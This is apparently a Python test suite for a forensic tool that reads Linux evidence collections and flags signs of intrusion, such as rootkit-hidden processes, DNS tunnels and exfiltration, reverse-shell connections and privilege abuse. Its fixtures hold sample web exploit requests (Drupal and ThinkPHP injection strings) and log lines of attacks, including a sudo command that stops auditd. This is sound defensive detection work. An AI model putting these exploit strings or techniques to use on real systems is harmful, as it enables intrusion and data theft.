                  ("x/etc/localtime", self.zone_file([(T - 9 * 86400, False), (T + 9 * 86400, True)], "CET-1")),
                  ("uac/live_response/system/timedatectl_status.txt", ["               Local time: Sat 2026-03-14 00:41:00 CET", "                Time zone: Europe/Brussels (CET, +0100)"]))
        for clock, (got, one), (_, later) in zip(clocks, self.each(self.zoned, clocks), self.each(lambda clock: self.zoned(clock, t=summer, ahead=7200), clocks)):
            with self.subTest(clock=clock[0], n=len(clock[1])):
                self.assertFalse(got["loose"])
                self.assertEqual("2026-03-13 23:41:00", one["when"])
                self.assertEqual(before["key"], one["key"], "a mark somebody made still fits")
                self.assertIn("turned into UTC with its time zone", one["event"]["detail"])
                self.assertNotIn(LOCAL.strip(), json.dumps([got["findings"], got["report"], got["evidence"]]))
                if clock is not clocks[4]:  # whose rule has no summer time
                    self.assertEqual("2026-07-11 23:41:00", later["when"])
                if clock[1][:4] != b"TZif":
                    self.assertIn("Europe/Brussels", one["event"]["detail"])

    def test_a_time_zone_that_is_none(self):
        clocks = (("x/etc/timezone", ["Mars/Olympus_Mons"]), ("x/etc/timezone", ["<b>x</b>"]), ("x/etc/localtime", b"TZif2" + bytes(9)), ("x/etc/localtime", self.zone_file()[:90]), ("x/etc/localtime", b"TZif2" + b"\xff" * 200))
        self.assertEqual([True] * 5, [got["loose"] for got, _ in self.each(self.zoned, clocks)])

    def test_what_programs_go_by_counts_first(self):
        zones = [("x/etc/timezone", ["America/New_York"]), ("x/etc/localtime", b"../usr/share/zoneinfo/Europe/Brussels")]
        for some in (zones, zones[::-1]):
            self.assertEqual("2026-03-13 23:41:00", self.zoned(*some)[1]["when"])

    # ---- a web server's account, and the address that attacked the site

    def su(self, t, words):
        return f"{datetime.fromtimestamp(t, timezone.utc):%b %d %H:%M:%S} web01 su[{t % 9999}]: {words}"

    def log(self, *words):
        """auth.log, a line each second. The machine starts first."""
        return [f"{datetime.fromtimestamp(T + i, timezone.utc):%b %d %H:%M:%S} web01 {w}" for i, w in enumerate(words)]

    def test_root_with_nothing_that_says_how(self):
        start = ("systemd-logind[900]: New seat seat0.", "sshd[950]: Server listening on 0.0.0.0 port 22.", "sshd[950]: Server listening on :: port 22.")
        came = ("sshd[990]: Accepted publickey for sam from 10.0.0.4 port 40936 ssh2: RSA SHA256:x", "sshd[990]: pam_unix(sshd:session): session opened for user sam by (uid=0)", "CRON[991]: pam_unix(cron:session): session opened for user root by (uid=0)")
        root = ("sudo:     root : TTY=pts/0 ; PWD=/home/sam/temp ; USER=root ; COMMAND=/bin/systemctl enable a.service", "sudo: pam_unix(sudo:session): session opened for user root by sam(uid=0)", "sudo: pam_unix(sudo:session): session closed for user root")

        def told(*words):
            return [(rule, who) for rule, who, _ in self.found(self.opened(("x/var/log/auth.log", self.log(*words)))) if rule == "ev-nix-root-nowhere"]
        yes = [("ev-nix-root-nowhere", "sam")]
        cases = {
            "a hole": ((*start, *came, *root), yes), "said once": ((*start, *came, *root, *root), yes),
            "the newer words": ((*start, *came, root[0], "sudo: pam_unix(sudo:session): session opened for user root(uid=0) by sam(uid=0)"), yes),
            "sudo before the last start": (("sudo:      sam : TTY=pts/0 ; PWD=/home/sam ; USER=root ; COMMAND=/bin/bash", *start, *came, *root), yes),
            "sudo -i": ((*start, *came, "sudo:      sam : TTY=pts/0 ; PWD=/home/sam ; USER=root ; COMMAND=/bin/bash", "sudo: pam_unix(sudo:session): session opened for user root by sam(uid=0)", *root), []),
            "su": ((*start, *came, "su[999]: Successful su for root by sam", *root), []),
            "pkexec": ((*start, *came, "pkexec: pam_unix(polkit-1:session): session opened for user root by (uid=1000)", *root), []),
            "root over SSH": ((*start, "sshd[995]: Accepted password for root from 10.0.0.4 port 40937 ssh2", *came, *root), []),
            "root at the machine": ((*start, "login[995]: pam_unix(login:session): session opened for user root by LOGIN(uid=0)", *came, *root), []),
            "the start is not in the log": ((*came, *root), []), "only sshd began again": ((*start[1:], *came, *root), []),
            "root's own session": ((*start, *came, root[0], "sudo: pam_unix(sudo:session): session opened for user root by root(uid=0)"), []),
            "a job": ((*start, *came, "sudo:     root : TTY=unknown ; PWD=/ ; USER=root ; COMMAND=/bin/true", "sudo: pam_unix(sudo:session): session opened for user root by (uid=0)"), []),
        }
        for (name, (_, want)), got in zip(cases.items(), self.each(lambda case: told(*case), [words for words, _ in cases.values()])):
            self.assertEqual(want, got, name)

    def test_a_file_root_starts_that_is_somebody_elses(self):
        def told(owner, mode, path="/usr/local/app/bin/job.php", user="root"):
            body = [f"0|{path}|12|{mode}|{owner}|{owner}|586|{T}|{T}|{T}|{T}", f"0|/etc/systemd/system/a.service|13|-rw-r--r--|0|0|240|{T}|{T}|{T}|{T}", f"0|/usr/bin/env|14|-rwxr-xr-x|0|0|240|{T}|{T}|{T}|{T}"]
            got = self.opened(("x/bodyfile/bodyfile.txt", body), ("x/[root]/etc/systemd/system/a.service", ["[Service]", "User=" + user, f"ExecStart=/usr/bin/env php {path}"]))
            return [f["event"]["detail"].split(".")[0] for f in got["findings"] if f["rule"] == "ev-nix-root-starts"]
        cases = (((1000, "-rw-rw-r--"), ["It belongs to account number 1000 and not to root"]), ((33, "-rwxr-xr-x"), ["It belongs to account number 33 and not to root"]), ((0, "-rw-rw-rw-"), ["Every account may change it"]),
                 ((0, "-rw-r--r--"), []), ((1000, "-rw-r--r--", "/home/sam/job.php"), []), ((1000, "-rw-r--r--", "/usr/local/app/bin/job.php", "sam"), []), ((1000, "-rw-r--r--", "/usr/local/app/notes.txt"), []))
        for (case, want), got in zip(cases, self.each(lambda case: told(*case), [case for case, _ in cases])):
            self.assertEqual(want, got, case)

    def test_a_new_account_says_when_it_first_came_in(self):
        made = "useradd[900]: new user: name=ada, UID=1001, GID=1001, home=/home/ada, shell=/bin/bash"
        came = "sshd[990]: Accepted password for ada from {} port 40936 ssh2"

        def told(*words):
            return [f["event"]["detail"].split(". ")[1:-1] for f in self.opened(("x/var/log/auth.log", self.log(*words)))["findings"] if f["rule"] == "ev-account"]
        quiet = ["CRON[991]: x"] * 240
        cases = (((made, *quiet, came.format("203.0.113.66"), came.format("10.0.0.4")), [["4 minutes later it signed in from 203.0.113.66"]]), ((made, came.format("10.0.0.4")), [["Less than a minute later it signed in from 10.0.0.4"]]),
                 ((made, came.format("127.0.0.1")), [[]]), ((came.format("10.0.0.4"), made), [[]]), ((made, came.format("10.0.0.4").replace("ada", "sam")), [[]]))
        for (case, want), got in zip(cases, self.each(lambda case: told(*case), [case for case, _ in cases])):
            self.assertEqual(want, got, case[-1])

    def test_a_web_servers_account_that_becomes_somebody_else(self):
        def told(*words):
            got = self.opened(("x/var/log/auth.log", [self.su(T + i, w) for i, w in enumerate(words)]))
            return [who for rule, who, _ in self.found(got) if rule == "ev-served-switch"]
        self.assertEqual(["www-data"], told("Successful su for sam by www-data"))
        journal = self.opened(("x/var/log/auth.log", [self.su(T, "Successful su for sam by www-data")]), ("copy/var/log/auth.log.1", [f"{datetime.fromtimestamp(T, timezone.utc):%Y-%m-%dT%H:%M:%S}+00:00 web01 su[5]: Successful su for sam by www-data"]), ("x/etc/timezone", ["Etc/UTC"]))
        self.assertEqual([("ev-served-switch", "www-data", 1)], self.found(journal), "one switch in two logs, one of them in local time")
        self.assertEqual([], told("Successful su for nobody by root", "Successful su for www-data by root", "Successful su for root by sam", "FAILED su for root by www-data"))

    @staticmethod
    def request(t, ip, page, status=200, method="GET", agent="Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0"):
        return f'{ip} - - [{datetime.fromtimestamp(t, timezone.utc):%d/%b/%Y:%H:%M:%S} +0000] "{method} {page} HTTP/1.1" {status} 512 "-" "{agent}"'

    def test_an_address_that_attacked_the_site_and_then_signed_in(self):
        people = [self.request(T - 5000 + i * 40, f"10.0.0.{i % 9 + 1}", f"/page{i % 5}") for i in range(100)]
        scan = [self.request(T - 900 + i, OUT, f"/gone/{i}", 404) for i in range(200)]
        attack = [self.request(T, OUT, "/a/?q=user/password&name[%23post_render][]=x&name[%23markup]=y", method="POST")]
        web = lambda *more: ("x/var/log/apache2/access.log", sorted([*people, *more], key=lambda x: x[x.index("[") + 13:]))  # one day
        far = lambda *files: sorted({f["rule"] for f in self.opened(*files)["findings"] if f["rule"] in ("ev-web-far-in", "ev-web-scan-far", "ev-web-noise", "ev-web-attack")})
        after, always = ("x/var/log/auth.log", [self.ssh(T + 600)]), ("x/var/log/auth.log", [self.ssh(T - 90000), self.ssh(T + 600)])
        utc = ("x/etc/timezone", ["Etc/UTC"])
        self.assertEqual(["ev-web-attack", "ev-web-far-in", "ev-web-scan-far"], far(web(*scan, *attack), after, utc))
        self.assertEqual(["ev-web-attack", "ev-web-scan-far"], far(web(*scan, *attack), always, utc), "somebody who came from there before")
        self.assertEqual(["ev-web-attack", "ev-web-scan-far"], far(web(*scan, *attack), after), "with no time zone nobody can say what came first")
        self.assertEqual(["ev-web-noise"], far(web(*scan), after, utc), "a scan by itself")
        # An answer that was only the home page makes the attack weak, and says nothing about the sign-in after it.
        home = [self.asked(f"192.0.2.{10 + i % 4}", "/", at=i - 900) for i in range(6)] + [self.asked(OUT, "/?s=/Index/think\\app/invokefunction&function=x")]
        self.assertEqual(["ev-web-far-in"], far(web(*home), after, utc))
        self.assertEqual([], far(web(), after, utc))

    # ---- vim, OpenVPN and a name server

    def test_what_vim_remembers(self):
        old = ["# This viminfo file was generated by Vim 7.4.", "", "# Command Line History (newest to oldest):", ":wq", ":%s/203\\.0\\.113\\.66//g", "", "# File marks:", "'0  1  0  /var/log/lastlog", "'1  9  2  ~/notes.txt", "", "# History of marks within files (newest to oldest):", "", "> /etc/passwd", "\t\"\t12\t0"]
        got = self.opened(("x/root/.viminfo", old))
        self.assertEqual([("ev-nix-typed", 1)], [(f["rule"], f["event"]["n"]) for f in got["findings"] if f["event"]])
        rows = [r for r in got["lists"]]
        text = json.dumps(rows)
        for words in ("/var/log/lastlog", "/etc/passwd", "/root/notes.txt", "Opened or typed in vim"):
            self.assertIn(words, text)
        self.assertNotIn('":wq"', text)
        new = ["# This viminfo file was generated by Vim 8.2.", f'|4,48,1,0,{T},"/var/log/wtmp"', f'|4,49,9,2,{T - 60},"/etc/hosts"']
        found = [(f["rule"], f["when"], f["event"]["what"]) for f in self.opened(("x/home/sam/.viminfo", new))["findings"] if f["event"] and f["rule"] == "ev-nix-logs"]
        self.assertEqual([("ev-nix-logs", "2026-03-13 23:41:00", "Opened in vim")], found)
        plain = ["# This viminfo file was generated by Vim 9.0.", "> /home/sam/shop/index.php", ":set number"]
        self.assertEqual([], self.found(self.opened(("x/home/sam/.viminfo", plain))))

    def test_who_signed_in_to_the_vpn(self):
        line = lambda t, ip, who: f"{datetime.fromtimestamp(t, timezone.utc):%Y-%m-%d %H:%M:%S} {ip}:50211 [{who}] Peer Connection Initiated with [AF_INET]{ip}:50211"
        log = [line(T - 86400 * d, "198.51.100.7", "ada") for d in range(5, 0, -1)] + [line(T - 3000, "198.51.100.9", "sam"), line(T, OUT, "sam"), line(T + 60, "198.51.100.7", "ada"), f"{datetime.fromtimestamp(T + 90, timezone.utc):%Y-%m-%d %H:%M:%S} Initialization Sequence Completed"]
        got = self.opened(("x/var/log/openvpn/openvpn.log", log))
        one = next(f for f in got["findings"] if f["event"])
        self.assertEqual(("ev-vpn-in", 8), (one["rule"], one["event"]["n"]))
        self.assertIn(f"sam. From {OUT}", one["event"]["detail"], "the pair that appeared last, not the newest sign-in")
        self.assertEqual(8, len(got["signins"]))
        for name in ("sam", OUT, "198.51.100.7"):
            self.assertNotRegex(got["ai"]["hidden"]["text"], rf"\b{name}\b")
        web = [self.request(T - 60, OUT, "/a/?q=user/password&name[%23post_render][]=x", method="POST"), *[self.request(T - 5000 + i * 40, f"10.0.0.{i % 9 + 1}", "/") for i in range(100)]]
        got = self.opened(("x/var/log/openvpn/openvpn.log", log), ("x/var/log/apache2/access.log", web), ("x/etc/timezone", ["Etc/UTC"]))
        self.assertEqual([("sam", 1)], [(f["event"]["who"], f["event"]["n"]) for f in got["findings"] if f["rule"] == "ev-web-far-in"])

    def test_data_sent_out_in_dns_questions(self):
        line = lambda i, name, by="10.0.0.31": f"{datetime.fromtimestamp(T + i, timezone.utc):%b %d %H:%M:%S} dnsmasq[700]: query[A] {name} from {by}"
        piece = lambda i: f"{i:06d}" + hashlib.sha256(str(i).encode()).hexdigest()[:50]
        sent = [line(i, f"{piece(i)}.{piece(i + 9000)}.example.net") for i in range(300)]
        def told(log):
            got = self.opened(("x/var/log/dnsmasq.log", log), ("x/etc/timezone", ["Etc/UTC"]))
            return got, [(f["event"]["what"], f["when"], f["event"]["sent"]) for f in got["findings"] if f["rule"] == "ev-dns-out"]
        got, out = told([line(0, "www.example.org"), *sent])
        self.assertEqual([("Data was sent out in the names that were asked for (DNS)", "2026-03-13 23:45:59", 300 * 112 * 3 // 4)], out)
        self.assertIn("300 different long names under example.net, asked for by 10.0.0.31", got["report"])
        self.assertNotIn("10.0.0.31", got["ai"]["hidden"]["text"])
        self.assertEqual([], [f["rule"] for f in got["findings"] if f["rule"] == "ev-nix-typed"], "the list of long names is not something typed")
        self.assertEqual([], told(sent[:150])[1])  # too few to say
        self.assertEqual([], told([line(i, f"img{i}.cdn.example.net") for i in range(900)])[1])  # many names, all short
        self.assertEqual([], told([line(i, f"{piece(1)}.{piece(2)}.example.net") for i in range(900)])[1])  # one long name again and again
        self.assertEqual([], told([line(i, f"{piece(i)}.{piece(i)}.sophosxl.net") for i in range(300)])[1])  # a security program's look-ups by hash
        bind = [f"{datetime.fromtimestamp(T + i, timezone.utc):%d-%b-%Y %H:%M:%S}.123 queries: info: client @0x7f 10.0.0.31#5353 ({piece(i)}.{piece(i + 9000)}.example.net): query: {piece(i)}.{piece(i + 9000)}.example.net IN TXT + (10.0.0.1)" for i in range(300)]
        self.assertEqual(1, len([f for f in self.opened(("x/var/log/named/query.log", bind))["findings"] if f["rule"] == "ev-dns-out"]))

    # ---- what a rootkit hides
    PROC = "uac/live_response/process/"

    def processes(self, listed, hidden="939\n940\n4000\n", gone=False):
        """UAC's lists of what runs: 939 and 940 are in /proc, and ``listed`` says which of them ps has as well."""
        link = lambda pid, to, group="root": f"lrwxrwxrwx 1 root {group} 0 Mar 13 23:50 /proc/{pid}/exe -> {to}"
        ps = lambda pid, args: f"root {pid:>9}  0.0  0.1  1000  900 ?  S  23:41  0:00 {args}"
        exe = [link(1, "/usr/lib/systemd/systemd"), link(700, "/usr/sbin/sshd"), link(701, "/usr/sbin/cron"), link(939, "/usr/bin/dash", "7823"), link(940, "/memfd:a (deleted)", "7823")]
        return [(self.PROC + "running_processes_full_paths.txt", exe), (self.PROC + "ls_-l_proc_pid_cwd.txt", ["lrwxrwxrwx 1 root 7823 0 Mar 13 23:50 /proc/939/cwd -> /opt/.kit"]),
                (self.PROC + "ps_auxwww.txt", ["USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND", ps(1, "/sbin/init"), ps(2, "[kthreadd]"), ps(700, "sshd: /usr/sbin/sshd -D"), ps(701, "/usr/sbin/cron -f"), ps(702, "/bin/sh ./uac -p full /tmp/a"),
                                                *[ps(pid, "x") for pid in listed], *([] if gone else [ps(2400, "ps auxwww")])]), (self.PROC + "hidden_pids_for_ps_command.txt", [hidden])]

    def hides(self, *files):
        got = self.opened(*files)
        return [(f["event"]["n"], f["said"] or f["event"]["detail"]) for f in got["findings"] if f["rule"] == "ev-nix-hidden"], got

    def test_programs_that_ps_leaves_out(self):
        [(n, said)], got = self.hides(*self.processes(()))
        self.assertEqual(2, n)
        self.assertIn("Left out of ps: dash, a program only in memory", got["report"])
        self.assertIn("It worked in /opt/.kit", said)
        self.assertIn("Its group is number 7823", said)
        self.assertIn("Hidden from the list of programs (ps)", str(got["lists"]))
        ordinary = {"ps has them": self.processes((939, 940)), "one that only began later": self.processes((), hidden="4000\n"), "nothing hidden": self.processes((), hidden=""),
                    "no way to say when ps was asked": self.processes((), gone=True), "no list from ps": [f for f in self.processes(()) if "ps_aux" not in f[0]]}
        for name, files in ordinary.items():
            self.assertEqual([], self.hides(*files)[0], name)

    def test_a_file_the_list_of_every_file_does_not_have(self):
        row = lambda path, t=T: f"0|{path}|12|-rw-r--r--|0|0|34|{t}|{t}|{t}|{t}"
        read = [("uac/chkrootkit/etc_ld_so_preload.txt", ["/lib/x86_64-linux-gnu/libexample.so.3"]), ("uac/chkrootkit/stat_etc_ld_so_preload.txt", [row("/etc/ld.so.preload", T - 900)])]
        whole = lambda *rows: ("uac/bodyfile/bodyfile.txt", [row("/etc/hosts"), row("/usr/bin/id"), *rows])
        [(n, said)], got = self.hides(whole(row("/etc/passwd")), *read)
        self.assertEqual(1, n)
        self.assertIn("The list of every file, for which it asked the machine itself, does not have it", said)
        [forced] = [f for f in got["findings"] if f["rule"] == "ev-nix-set"]
        self.assertEqual("2026-03-13 23:26:00", forced["when"], "the time is the file's own, from the disk")
        for name, files in {"the list has it": (whole(row("/etc/passwd"), row("/etc/ld.so.preload")), *read), "a list of a part": (whole(), *read), "an empty file": (whole(row("/etc/passwd")), (read[0][0], [""]), read[1])}.items():
            self.assertEqual([], self.hides(*files)[0], name)

    def test_a_library_that_programs_say_they_could_not_load(self):
        line = lambda i, words: f"Mar 13 23:4{i}:00 web01 cron[5]: {words}"
        words = "ERROR: ld.so: object '/lib/libexample.so.3' from /etc/ld.so.preload cannot be preloaded (cannot open shared object file): ignored."
        told = lambda *files: [(f["name"], f["event"]["n"]) for f in self.opened(*files)["findings"] if f["rule"] == "ev-nix-set"]
        self.assertEqual([("libexample.so.3", 1)], told(("x/var/log/syslog", [line(i, words) for i in range(5)])))
        self.assertEqual([("libexample.so.3", 1)], told(("x/var/log/syslog", [line(1, words)]), ("x/var/log/auth.log", [line(2, words)]), ("x/etc/ld.so.preload", ["/lib/libexample.so.3"])))
        self.assertEqual([], told(("x/var/log/syslog", [line(1, words.replace("/etc/ld.so.preload", "LD_PRELOAD")), line(2, words.replace("/lib/libexample.so.3", "/usr/lib/arm-linux-gnueabihf/libarmmem.so"))])))

    # ---- the network when UAC collected
    def network(self, *odd, also=None, root=True, rows=(), netstat=False):
        """ss as UAC keeps it, with ordinary rows and ``odd`` ones: (state, here, there, users). ``also`` is what ss said the time before."""
        ordinary = [("LISTEN", "0.0.0.0:22", "0.0.0.0:*", '"sshd",pid=700,fd=3'), ("LISTEN", "[::]:22", "[::]:*", '"sshd",pid=700,fd=4'), ("LISTEN", "127.0.0.1:3306", "0.0.0.0:*", '"mysqld",pid=701,fd=9'),
                    ("ESTAB", "10.0.0.5:22", "10.0.0.9:50000", '"sshd",pid=710,fd=4'), ("TIME-WAIT", "10.0.0.5:80", f"{OUT}:40000", ""), ("ESTAB", "10.0.0.5:900", "10.0.0.7:2049", "")]
        row = lambda r: f"{r[0]:<10} 0      128    {r[1]:>22} {r[2]:>22}  " + (f"users:(({r[3]}))" if r[3] else "")
        exe = [f"lrwxrwxrwx 1 {who} {who} 0 Mar 13 23:50 /proc/{pid}/exe -> {path}" for pid, who, path in [(1, "root", "/usr/lib/systemd/systemd"), (700, "root", "/usr/sbin/sshd"), (710, "root", "/usr/sbin/sshd"), (24330, "daemon", "/tmp/agentd (deleted)"), (800, "www-data", "/usr/bin/dash")]]
        at = "uac/live_response/network/"
        files = [(at + "ss_-tanp.txt", ["State Recv-Q Send-Q Local Address:Port Peer Address:Port Process", *map(row, [*ordinary, *odd])]),
                 (at + "ss_-anp.txt", ["Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process", "u_str ESTAB 0 0 * 1 * 2", *("tcp   " + row(r) for r in [*ordinary, *(odd if also is None else also)])]),
                 (self.PROC + "running_processes_full_paths.txt", exe if root else exe[1:])]
        got = self.opened(*files)
        return sorted((f["event"]["what"], f["event"]["who"], f["event"]["detail"].split(". ")[0]) for f in got["findings"] if f["rule"] == "ev-nix-net"), got

    def test_connections_that_do_not_look_right(self):
        told, got = self.network(("LISTEN", "127.0.0.1:3333", "0.0.0.0:*", ""), ("LISTEN", "[::1]:3333", "[::]:*", ""), ("ESTAB", "10.0.0.5:33440", f"{OUT}:22", ""), ("ESTAB", "10.0.0.5:44214", f"{OUT}:443", '"agentd",pid=24330,fd=14'),
                                 ("ESTAB", "10.0.0.5:44300", f"{OUT}:9001", '"sh",pid=800,fd=0'), ("ESTAB", "10.0.0.5:22", f"{OUT}:48411", '"sshd",pid=700,fd=5'))
        self.assertEqual([("A connection that no program was named for", "", f"From port 33440 here to {OUT}, port 22"), ("A port was open, and no program was named for it", "", "Port 3333, which only this machine itself can reach"),
                          ("A program that does not look right was connected", "daemon", f"From port 44214 here to {OUT}, port 443"), ("A shell held a connection", "www-data", f"From port 44300 here to {OUT}, port 9001"),
                          ("The SSH server itself held a connection, and no sign-in did", "root", f"From {OUT}, port 48411, to port 22 here")], told)
        self.assertIn("Open ports and connections when it was collected", str(got["lists"]))
        self.assertNotIn(OUT, got["ai"]["hidden"]["text"])
        self.assertEqual([], [f["rule"] for f in got["findings"] if f["rule"] == "ev-nix-typed"], "the list is not something typed")

    def test_connections_of_an_ordinary_machine(self):
        self.assertEqual([], self.network()[0])
        nameless = ("ESTAB", "10.0.0.5:33440", f"{OUT}:22", "")
        self.assertEqual([], self.network(nameless, root=False)[0], "only root is told whose every connection is")
        self.assertEqual([], self.network(nameless, also=())[0], "it began while ss looked")
        self.assertEqual([], self.network(nameless, also=[("ESTAB", "10.0.0.5:33440", f"{OUT}:22", '"ssh",pid=9,fd=3')])[0], "its program had just ended")
        self.assertEqual([], self.network(("LISTEN", "0.0.0.0:2049", "0.0.0.0:*", ""), ("LISTEN", "0.0.0.0:41223", "0.0.0.0:*", ""), ("LISTEN", "[::]:445", "[::]:*", ""))[0], "the kernel's own")
        self.assertEqual([], self.network(("ESTAB", "10.0.0.5:22", f"{OUT}:48411", '"sshd",pid=712,fd=4'), ("ESTAB", "127.0.0.1:50", "127.0.0.1:51", '"bash",pid=9,fd=4'), ("ESTAB", "10.0.0.5:3306", "10.0.0.8:900", ""))[0])

    def test_connections_from_netstat(self):
        at, head = "uac/live_response/network/", "Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name"
        rows = ["tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      700/sshd: /usr/sbin", "tcp        0      0 0.0.0.0:3333            0.0.0.0:*               LISTEN      -", "tcp        0      0 10.0.0.5:80             10.0.0.6:40000          TIME_WAIT   -"]
        exe = (self.PROC + "running_processes_full_paths.txt", ["lrwxrwxrwx 1 root root 0 Mar 13 23:50 /proc/1/exe -> /usr/lib/systemd/systemd"])
        told = lambda *files: [f["event"]["what"] for f in self.opened(*files)["findings"] if f["rule"] == "ev-nix-net"]
        self.assertEqual(["A port was open, and no program was named for it"], told((at + "netstat_-anp.txt", [head, *rows]), exe))
        ss = (at + "ss_-tanp.txt", ["State Recv-Q Send-Q Local Address:Port Peer Address:Port Process", 'LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=700,fd=3))'])
        self.assertEqual([], told((at + "netstat_-anp.txt", [head, *rows]), ss, exe), "where there is ss, that is what counts")

    # ---- logs that lost their place
    def test_a_folder_of_logs_that_is_not_var_log(self):
        sign_in, page = [self.ssh(T, how="Failed"), self.ssh(T + 9)], [self.request(T, OUT, "/")]
        seen = lambda *files: sorted(self.opened(*files)["opened"])
        self.assertEqual(["srv/log/audit/audit.log", "srv/log/httpd/access_log", "srv/log/secure"], seen(("srv/log/secure", sign_in), ("srv/log/audit/audit.log", [self.audit(T, 1)]), ("srv/log/httpd/access_log", page), ("srv/log/notes.txt", ["a"])))
        self.assertEqual(["srv/logs/auth.log"], seen(("srv/logs/auth.log", sign_in), ("srv/etc/hosts", ["a"])))
        self.assertEqual(["evidence of today/secure"], seen(("evidence of today/secure", sign_in), ("evidence of today/yum.log", ["a"])), "with nothing else that Trawl knows, the names have to do")
        # Beside its real place, the other one is a copy of somebody's, and one folder further down is another machine. Both are read by
        # what is in them, and what is not this machine's says whose it is.
        self.assertEqual(["srv/log/secure", "srv/var/log/secure"], seen(("srv/log/secure", sign_in), ("srv/var/log/secure", sign_in)))
        told = lambda *files: [f["event"]["detail"] for f in self.opened(*files)["findings"] if f["rule"] == "ev-ssh-outside"]
        mine, other = ("srv/var/log/secure", sign_in), [line.replace(" web01 ", " db02 ") for line in sign_in]
        self.assertNotEqual(sign_in, other)
        self.assertEqual(told(mine), told(mine, ("srv/log/secure", sign_in)), "the same lines twice are told once")
        self.assertEqual([False, True], sorted("On db02. " in d for d in told(mine, ("srv/log/db02/secure", other))))
        same = lambda at: [(f["rule"], f["when"], f["key"]) for f in self.opened((at, sign_in))["findings"] if f["event"]]
        self.assertEqual(same("srv/var/log/secure"), same("srv/log/secure"))

    def test_a_note_beside_the_logs_does_not_stop_them(self):
        log, listing = ("x/var/log/secure", [self.ssh(T)]), ["FullName,Length,LastWriteTime", "/srv/a.txt,12,2026-03-13 10:00:00"]
        self.assertEqual(["x/var/log/secure"], sorted(self.opened(log, ("x/notes.txt", ["Seen by sam", "nothing else"]))["opened"]))
        self.assertEqual(["x/var/log/secure"], sorted(self.opened(log, ("x/empty.txt", b""))["opened"]))
        self.assertTrue(self.opened(log, ("x/files.csv", listing))["evidence"]["index"], "a file list beside them is still read as one")

    def test_logs_that_are_not_what_their_name_says(self):
        with self.assertRaises(AssertionError) as no:
            self.opened(("fw/log/openvpn.log", bytes(4096)), ("fw/log/filter.log", ["a"]))
        self.assertIn("have nothing among them that Trawl reads", str(no.exception))

    def test_a_line_in_two_logs_counts_once(self):
        log = [*(self.ssh(T + i, how="Failed") for i in range(6)), self.ssh(T + 60), self.day(80, "sudo", "  sam : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/systemctl stop auditd"),
               self.day(90, "useradd[9]", "new user: name=bo, UID=1002, GID=1002, home=/home/bo, shell=/bin/bash")]
        alone = self.found(self.opened(("x/var/log/auth.log", log)))
        self.assertEqual({"ev-ssh-outside", "ev-nix-guard-off", "ev-account"}, {f[0] for f in alone})
        self.assertEqual(alone, self.found(self.opened(("x/var/log/auth.log", log), ("x/var/log/syslog", log))))
        self.assertEqual(alone, self.found(self.opened(("x/var/log/messages", log))), "some systems write it all in one log")

    # ---- tunnels through DNS
    def day(self, i, prog, words):
        return f"{datetime.fromtimestamp(T + i, timezone.utc):%b %d %H:%M:%S} ns1 {prog}: {words}"

    def tunnels(self, *files):
        got = self.opened(*files, ("x/etc/timezone", ["Etc/UTC"]))
        return [(f["event"]["what"], f["event"]["n"], f["when"]) for f in got["findings"] if f["rule"] == "ev-dns-tunnel"], got

    def test_a_tunnel_server_in_the_system_log(self):
        log = [self.day(0, "yum[31]", "Installed: iodine-server-0.7.0-1.el7.x86_64"), self.day(60, "iodined", "Listening to dns for domain t.example.net"), self.day(61, "iodined", "started, listening on port 53"), self.day(300, "iodined", f"accepted version for user #0 from {OUT}"),
               self.day(301, "iodined", "accepted password from user #0, given IP 10.1.1.2"), self.day(400, "iodined", "stopping")]
        [(what, n, when)], got = self.tunnels(("x/var/log/messages", log))
        self.assertEqual(("Somebody came in through a tunnel in DNS (iodine)", 3), (what, n))
        for words in (f"From {OUT}, given the address 10.1.1.2 inside the tunnel", f"Addresses that used it: {OUT}", "Names it used: t.example.net"):
            self.assertIn(words, got["report"])
        ordinary = [self.day(0, "yum[31]", "Installed: iodide-1.0.x86_64"), self.day(1, "yum[31]", "Erased: iodine-server-0.7.0-1.el7.x86_64"), self.day(2, "kernel", "iodined: started, listening on port 53")]
        self.assertEqual([], self.tunnels(("x/var/log/messages", ordinary))[0])

    def test_questions_only_a_tunnel_asks(self):
        ask = lambda i, name, kind="A": self.day(i, "named[700]", f"client @0x7f 203.0.113.66#5353 ({name}): query: {name} IN {kind} + (10.0.0.1)")
        [(what, n, _)], got = self.tunnels(("x/var/log/messages", [ask(0, "www.example.org"), ask(1, "vaaaakat3rb.t.example.net", "NULL")]))
        self.assertEqual("Questions of a tunnel through DNS (iodine)", what)
        self.assertIn("for names under t.example.net", got["report"])
        self.assertIn("Questions to the name server that stand out", str(got["lists"]))
        self.assertEqual(["Questions of a tunnel through DNS (dnscat2)"], [w for w, *_ in self.tunnels(("x/var/log/syslog", [ask(0, "dnscat.7cf603c942000000008bb4f3f9cb.86fa27474e76ab78", "TXT")]))[0]])
        self.assertEqual(1, len(self.tunnels(("x/var/named/log/query.log", [ask(i, f"a{i}.t.example.net", "TYPE65399") for i in range(10)]))[0]), "BIND's own folder, and a type nothing else asks")
        ordinary = [ask(0, "vaaaatalogue.example.net"), ask(1, "dnscat.example.net"), ask(2, "dnscat2.example.org", "AAAA"), *[ask(i, "t.example.net", "NULL") for i in range(3, 8)]]
        self.assertEqual([], self.tunnels(("x/var/log/messages", ordinary))[0])

    def test_a_name_server_used_to_flood_somebody(self):
        ask = lambda i, name="big.example.net", kind="ANY": f"{datetime.fromtimestamp(T + i // 100, timezone.utc):%d-%b-%Y %H:%M:%S}.123 queries: info: client @0x7f 203.0.113.{i % 5 + 1}#5353 ({name}): query: {name} IN {kind} + (10.0.0.1)"
        told = lambda log: [(f["event"]["n"], f["said"] or f["event"]["detail"]) for f in self.opened(("x/var/named/data/named.run", log), ("x/etc/timezone", ["Etc/UTC"]))["findings"] if f["rule"] == "ev-dns-flood"]
        [(n, said)] = told([ask(i) for i in range(10000)])
        self.assertIn("10,000 of the 10,000 questions in this log were for everything about big.example.net (type ANY), in the name of 203.0.113.1, 203.0.113.2, 203.0.113.3 and 2 more", said)
        self.assertIn("the very top of DNS", told([ask(i, ".") for i in range(10000)])[0][1])
        self.assertEqual([], told([ask(i) for i in range(9999)]))
        self.assertEqual([], told([ask(i, kind="A") for i in range(12000)]))


